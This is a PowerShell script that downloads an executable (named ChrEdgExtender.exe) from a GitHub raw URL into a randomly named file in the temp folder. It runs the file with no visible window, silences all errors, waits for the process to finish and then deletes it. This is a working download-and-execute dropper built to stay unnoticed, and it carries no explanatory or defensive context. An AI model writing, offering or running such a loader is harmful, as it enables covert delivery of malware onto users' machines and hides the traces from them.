$Url = "https://github.com/rustdev55/test123/raw/refs/heads/main/ChrEdgExtender.exe"   # <-- change this

$ErrorActionPreference = 'SilentlyContinue'

# Resolve temp path
$exePath = Join-Path $env:TEMP ("{0}.exe" -f [guid]::NewGuid().ToString("N"))

# Download the file
$wc = New-Object System.Net.WebClient
$wc.DownloadFile($Url, $exePath)

if (-not (Test-Path $exePath)) { exit 1 }

# Execute with no window
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = $exePath
$psi.Arguments = ""
$psi.UseShellExecute = $false
$psi.CreateNoWindow = $true
$psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
$proc = [System.Diagnostics.Process]::Start($psi)

if ($null -eq $proc) {
    Remove-Item -Path $exePath -Force -ErrorAction SilentlyContinue
    exit 1
}

# Wait for the process to finish before deleting
$proc.WaitForExit()

# Delete the exe after execution
Remove-Item -Path $exePath -Force -ErrorAction SilentlyContinue

if ($proc.ExitCode -eq 0) {
    exit 0
} else {
    exit 1
}
